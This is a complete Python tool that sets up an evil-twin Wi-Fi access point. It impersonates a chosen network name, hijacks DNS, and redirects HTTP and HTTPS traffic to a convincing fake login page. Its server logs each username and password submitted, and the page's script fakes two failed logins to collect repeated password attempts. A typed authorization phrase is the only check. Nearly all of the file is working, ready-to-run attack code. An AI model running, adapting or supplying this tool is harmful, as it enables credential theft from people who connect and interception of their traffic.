#!/usr/bin/env python3
"""
Evil Twin + Captive Portal Attack Framework
Creates rogue AP with credential harvesting portal
AUTHORIZED PENETRATION TESTING ONLY - CONTROLLED ENVIRONMENTS

Components:
- hostapd (rogue AP)
- dnsmasq (DHCP/DNS)
- iptables (traffic routing)
- PHP/Python web server (captive portal)
"""

import os
import sys
import subprocess
import argparse
from pathlib import Path
from datetime import datetime
from colorama import Fore, Style, init
import shutil
import time
import signal

init(autoreset=True)


class EvilTwinPortal:
    """Evil Twin Access Point with Captive Portal"""
    
    def __init__(self, interface: str, target_ssid: str, channel: int):
        self.interface = interface
        self.target_ssid = target_ssid
        self.channel = channel
        self.output_dir = "evil_twin_logs"
        self.web_root = "captive_portal"
        self.processes = []
        
        os.makedirs(self.output_dir, exist_ok=True)
        os.makedirs(self.web_root, exist_ok=True)
    
    def verify_authorization(self) -> bool:
        """CRITICAL authorization check"""
        print(f"\n{Fore.RED}{'='*70}")
        print(f"{Fore.RED}CRITICAL: EVIL TWIN ATTACK - EXPLICIT AUTHORIZATION REQUIRED")
        print(f"{Fore.RED}{'='*70}\n")
        print(f"{Fore.YELLOW}WARNING: This creates a deceptive access point that:")
        print(f"  • Impersonates a legitimate network")
        print(f"  • Captures user credentials")
        print(f"  • Intercepts all traffic")
        print(f"  • May constitute wire fraud if unauthorized\n")
        print(f"{Fore.RED}This is ONLY legal with explicit written authorization!")
        print(f"{Fore.RED}Improper use may result in criminal prosecution!\n")
        print(f"{Fore.WHITE}Target SSID: {self.target_ssid}")
        print(f"{Fore.WHITE}Channel: {self.channel}\n")
        print(f"{Fore.WHITE}Type 'I HAVE EXPLICIT WRITTEN AUTHORIZATION' to proceed: {Fore.RESET}", end='')
        
        response = input().strip()
        if response != 'I HAVE EXPLICIT WRITTEN AUTHORIZATION':
            print(f"\n{Fore.RED}[!] Authorization not confirmed. Exiting.")
            return False
        
        self._log_authorization()
        print(f"\n{Fore.GREEN}[+] Proceeding with evil twin setup...")
        return True
    
    def _log_authorization(self):
        """Log authorization confirmation"""
        log_file = f"{self.output_dir}/authorization_log.txt"
        with open(log_file, 'a') as f:
            f.write(f"\n{'='*70}\n")
            f.write(f"Evil Twin Authorization: {datetime.now()}\n")
            f.write(f"User: {os.getenv('USER', 'unknown')}\n")
            f.write(f"Target SSID: {self.target_ssid}\n")
            f.write(f"Channel: {self.channel}\n")
            f.write(f"{'='*70}\n")
    
    def check_dependencies(self) -> bool:
        """Check required tools"""
        required = {
            'hostapd': 'sudo apt install hostapd',
            'dnsmasq': 'sudo apt install dnsmasq',
            'iptables': 'sudo apt install iptables',
            'python3': 'Pre-installed on most systems'
        }
        
        missing = []
        for tool, install in required.items():
            if not self._command_exists(tool):
                missing.append((tool, install))
        
        if missing:
            print(f"{Fore.RED}[!] Missing dependencies:")
            for tool, install in missing:
                print(f"    {tool}: {install}")
            return False
        
        print(f"{Fore.GREEN}[+] All dependencies available")
        return True
    
    def _command_exists(self, command: str) -> bool:
        """Check if command exists"""
        return subprocess.run(
            ['which', command],
            capture_output=True
        ).returncode == 0
    
    def create_hostapd_config(self) -> str:
        """Create hostapd configuration for fake AP"""
        config_file = f"{self.output_dir}/hostapd.conf"
        
        config = f"""# Hostapd configuration for Evil Twin AP
interface={self.interface}
driver=nl80211
ssid={self.target_ssid}
hw_mode=g
channel={self.channel}
macaddr_acl=0
ignore_broadcast_ssid=0

# Open authentication (no encryption) - easier to attract victims
auth_algs=1
wpa=0

# Or use WPA2 if you want to appear more legitimate
# wpa=2
# wpa_passphrase=password123
# wpa_key_mgmt=WPA-PSK
# wpa_pairwise=CCMP
# rsn_pairwise=CCMP
"""
        
        with open(config_file, 'w') as f:
            f.write(config)
        
        return config_file
    
    def create_dnsmasq_config(self) -> str:
        """Create dnsmasq configuration for DHCP and DNS"""
        config_file = f"{self.output_dir}/dnsmasq.conf"
        
        config = f"""# dnsmasq configuration for Evil Twin
interface={self.interface}
dhcp-range=10.0.0.10,10.0.0.250,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
log-queries
log-dhcp
listen-address=10.0.0.1

# Redirect all DNS queries to our captive portal
address=/#/10.0.0.1
"""
        
        with open(config_file, 'w') as f:
            f.write(config)
        
        return config_file
    
    def create_captive_portal_page(self):
        """Create HTML captive portal page"""
        html_file = f"{self.web_root}/index.html"
        
        # Realistic-looking WiFi login page
        html_content = """<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WiFi Authentication Required</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Arial, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .container {
            background: white;
            border-radius: 10px;
            box-shadow: 0 10px 40px rgba(0,0,0,0.1);
            max-width: 400px;
            width: 100%;
            padding: 40px;
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .wifi-icon {
            font-size: 60px;
            color: #667eea;
        }
        h1 {
            text-align: center;
            color: #333;
            font-size: 24px;
            margin-bottom: 10px;
        }
        .subtitle {
            text-align: center;
            color: #666;
            font-size: 14px;
            margin-bottom: 30px;
        }
        .network-info {
            background: #f5f5f5;
            padding: 15px;
            border-radius: 5px;
            margin-bottom: 20px;
        }
        .network-name {
            font-weight: 600;
            color: #333;
            font-size: 16px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        label {
            display: block;
            margin-bottom: 8px;
            color: #333;
            font-size: 14px;
            font-weight: 500;
        }
        input[type="text"],
        input[type="password"] {
            width: 100%;
            padding: 12px;
            border: 1px solid #ddd;
            border-radius: 5px;
            font-size: 15px;
            transition: border-color 0.3s;
        }
        input[type="text"]:focus,
        input[type="password"]:focus {
            outline: none;
            border-color: #667eea;
        }
        button {
            width: 100%;
            padding: 14px;
            background: #667eea;
            color: white;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: background 0.3s;
        }
        button:hover {
            background: #5568d3;
        }
        .footer {
            margin-top: 20px;
            text-align: center;
            font-size: 12px;
            color: #999;
        }
        .error {
            background: #fee;
            border: 1px solid #fcc;
            color: #c33;
            padding: 10px;
            border-radius: 5px;
            margin-bottom: 20px;
            display: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <div class="wifi-icon">📶</div>
        </div>
        <h1>WiFi Authentication</h1>
        <p class="subtitle">Please sign in to access the internet</p>
        
        <div class="network-info">
            <div class="network-name">Connected to: """ + f"{self.target_ssid}" + """</div>
        </div>
        
        <div class="error" id="error">
            Invalid credentials. Please try again.
        </div>
        
        <form action="/login" method="POST" id="loginForm">
            <div class="form-group">
                <label for="username">Username or Email</label>
                <input type="text" id="username" name="username" required autofocus>
            </div>
            
            <div class="form-group">
                <label for="password">Password</label>
                <input type="password" id="password" name="password" required>
            </div>
            
            <button type="submit">Connect to Internet</button>
        </form>
        
        <div class="footer">
            Secure WiFi Authentication
        </div>
    </div>
    
    <script>
        // Simulate failed login to harvest multiple password attempts
        let attempts = 0;
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            attempts++;
            if (attempts < 3) {
                e.preventDefault();
                document.getElementById('error').style.display = 'block';
                setTimeout(() => {
                    document.getElementById('error').style.display = 'none';
                }, 3000);
            }
            // On 3rd attempt, let it submit (shows success page)
        });
    </script>
</body>
</html>
"""
        
        with open(html_file, 'w') as f:
            f.write(html_content)
    
    def create_credential_logger(self) -> str:
        """Create Python script to log credentials"""
        script_file = f"{self.web_root}/server.py"
        
        script_content = f"""#!/usr/bin/env python3
\"\"\"
Simple HTTP server with credential logging
For authorized penetration testing only
\"\"\"

import http.server
import socketserver
import urllib.parse
from datetime import datetime
import os

PORT = 80
LOG_FILE = '{self.output_dir}/captured_credentials.log'

class CredentialLogger(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        # Serve index.html for all requests (captive portal behavior)
        if self.path == '/' or self.path.startswith('/generate_204') or 'success' in self.path:
            self.path = '/index.html'
        return http.server.SimpleHTTPRequestHandler.do_GET(self)
    
    def do_POST(self):
        if self.path == '/login':
            # Parse credentials
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length)
            params = urllib.parse.parse_qs(post_data.decode('utf-8'))
            
            username = params.get('username', [''])[0]
            password = params.get('password', [''])[0]
            
            # Log credentials
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            client_ip = self.client_address[0]
            
            log_entry = f"[{{timestamp}}] IP: {{client_ip}} | Username: {{username}} | Password: {{password}}\\n"
            
            with open(LOG_FILE, 'a') as f:
                f.write(log_entry)
            
            print(f"[+] Captured: {{username}}:{{password}} from {{client_ip}}")
            
            # Send success page
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            
            success_html = '''
            <!DOCTYPE html>
            <html>
            <head>
                <title>Connected</title>
                <meta http-equiv="refresh" content="2;url=https://www.google.com">
                <style>
                    body {{
                        font-family: Arial, sans-serif;
                        display: flex;
                        align-items: center;
                        justify-content: center;
                        height: 100vh;
                        margin: 0;
                        background: #f0f0f0;
                    }}
                    .message {{
                        text-align: center;
                        background: white;
                        padding: 40px;
                        border-radius: 10px;
                        box-shadow: 0 2px 10px rgba(0,0,0,0.1);
                    }}
                    .success {{
                        color: #28a745;
                        font-size: 50px;
                        margin-bottom: 20px;
                    }}
                </style>
            </head>
            <body>
                <div class="message">
                    <div class="success">✓</div>
                    <h1>Successfully Connected</h1>
                    <p>You now have access to the internet.</p>
                    <p>Redirecting...</p>
                </div>
            </body>
            </html>
            '''
            
            self.wfile.write(success_html.encode())
        else:
            self.send_error(404)

os.chdir('{self.web_root}')
print(f'[*] Starting credential logger on port {{PORT}}')
print(f'[*] Logging to: {{LOG_FILE}}')

with socketserver.TCPServer(("", PORT), CredentialLogger) as httpd:
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print('\\n[*] Server stopped')
"""
        
        with open(script_file, 'w') as f:
            f.write(script_content)
        
        os.chmod(script_file, 0o755)
        return script_file
    
    def setup_network(self):
        """Configure network interfaces and routing"""
        print(f"{Fore.YELLOW}[*] Configuring network...")
        
        # Bring interface down
        subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'down'], check=True)
        
        # Set interface mode to master (AP mode)
        subprocess.run(['sudo', 'iw', 'dev', self.interface, 'set', 'type', '__ap'], check=False)
        
        # Bring interface up
        subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'up'], check=True)
        
        # Assign IP address
        subprocess.run(['sudo', 'ip', 'addr', 'flush', 'dev', self.interface])
        subprocess.run(['sudo', 'ip', 'addr', 'add', '10.0.0.1/24', 'dev', self.interface], check=True)
        
        # Enable IP forwarding
        subprocess.run(['sudo', 'sysctl', '-w', 'net.ipv4.ip_forward=1'], check=True)
        
        print(f"{Fore.GREEN}[+] Network configured")
    
    def setup_iptables(self):
        """Configure iptables for traffic redirection"""
        print(f"{Fore.YELLOW}[*] Configuring iptables...")
        
        # Flush existing rules
        subprocess.run(['sudo', 'iptables', '-F'])
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-F'])
        
        # Redirect HTTP to our web server
        subprocess.run([
            'sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING',
            '-i', self.interface, '-p', 'tcp', '--dport', '80',
            '-j', 'DNAT', '--to-destination', '10.0.0.1:80'
        ])
        
        # Redirect HTTPS to HTTP (force downgrade for captive portal)
        subprocess.run([
            'sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING',
            '-i', self.interface, '-p', 'tcp', '--dport', '443',
            '-j', 'REDIRECT', '--to-port', '80'
        ])
        
        print(f"{Fore.GREEN}[+] iptables configured")
    
    def start_hostapd(self, config_file: str):
        """Start hostapd (fake AP)"""
        print(f"{Fore.YELLOW}[*] Starting hostapd...")
        
        proc = subprocess.Popen(
            ['sudo', 'hostapd', config_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        
        self.processes.append(('hostapd', proc))
        time.sleep(2)
        
        if proc.poll() is None:
            print(f"{Fore.GREEN}[+] Fake AP started: {self.target_ssid}")
        else:
            print(f"{Fore.RED}[!] hostapd failed to start")
    
    def start_dnsmasq(self, config_file: str):
        """Start dnsmasq (DHCP/DNS)"""
        print(f"{Fore.YELLOW}[*] Starting dnsmasq...")
        
        proc = subprocess.Popen(
            ['sudo', 'dnsmasq', '-C', config_file, '-d'],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        
        self.processes.append(('dnsmasq', proc))
        time.sleep(1)
        
        print(f"{Fore.GREEN}[+] DHCP/DNS server started")
    
    def start_web_server(self, script_file: str):
        """Start credential logging web server"""
        print(f"{Fore.YELLOW}[*] Starting web server...")
        
        proc = subprocess.Popen(
            ['sudo', 'python3', script_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT
        )
        
        self.processes.append(('web_server', proc))
        time.sleep(1)
        
        print(f"{Fore.GREEN}[+] Captive portal web server started")
    
    def monitor_credentials(self):
        """Monitor and display captured credentials"""
        cred_file = f"{self.output_dir}/captured_credentials.log"
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Evil Twin Active - Monitoring Credentials")
        print(f"{Fore.CYAN}{'='*70}\n")
        print(f"{Fore.WHITE}Fake SSID: {self.target_ssid}")
        print(f"{Fore.WHITE}Channel: {self.channel}")
        print(f"{Fore.WHITE}Credential Log: {cred_file}\n")
        print(f"{Fore.YELLOW}Press Ctrl+C to stop\n")
        
        # Tail the credential log
        if os.path.exists(cred_file):
            subprocess.run(['tail', '-f', cred_file])
        else:
            print(f"{Fore.YELLOW}[*] Waiting for credentials...")
            try:
                while True:
                    if os.path.exists(cred_file):
                        with open(cred_file, 'r') as f:
                            print(f.read(), end='')
                    time.sleep(2)
            except KeyboardInterrupt:
                pass
    
    def cleanup(self):
        """Stop all processes and cleanup"""
        print(f"\n\n{Fore.YELLOW}[*] Cleaning up...")
        
        # Stop all processes
        for name, proc in self.processes:
            print(f"{Fore.YELLOW}[*] Stopping {name}...")
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except:
                proc.kill()
        
        # Flush iptables
        subprocess.run(['sudo', 'iptables', '-F'], check=False)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-F'], check=False)
        
        # Restore interface
        subprocess.run(['sudo', 'ip', 'addr', 'flush', 'dev', self.interface], check=False)
        
        print(f"{Fore.GREEN}[+] Cleanup complete")
    
    def run_full_attack(self):
        """Execute full evil twin attack"""
        try:
            # Create configurations
            hostapd_conf = self.create_hostapd_config()
            dnsmasq_conf = self.create_dnsmasq_config()
            self.create_captive_portal_page()
            web_script = self.create_credential_logger()
            
            # Setup
            self.setup_network()
            self.setup_iptables()
            
            # Start services
            self.start_hostapd(hostapd_conf)
            self.start_dnsmasq(dnsmasq_conf)
            self.start_web_server(web_script)
            
            # Monitor
            self.monitor_credentials()
            
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Attack stopped by user")
        except Exception as e:
            print(f"\n{Fore.RED}[!] Error: {e}")
        finally:
            self.cleanup()


def main():
    """Main execution"""
    parser = argparse.ArgumentParser(
        description='Evil Twin + Captive Portal - Authorized Testing ONLY'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface for fake AP'
    )
    parser.add_argument(
        '--ssid', '-e',
        required=True,
        help='Target SSID to impersonate'
    )
    parser.add_argument(
        '--channel', '-c',
        type=int,
        required=True,
        help='WiFi channel'
    )
    
    args = parser.parse_args()
    
    portal = EvilTwinPortal(args.interface, args.ssid, args.channel)
    
    # CRITICAL authorization check
    if not portal.verify_authorization():
        sys.exit(1)
    
    # Check dependencies
    if not portal.check_dependencies():
        sys.exit(1)
    
    # Run attack
    portal.run_full_attack()


if __name__ == '__main__':
    main()
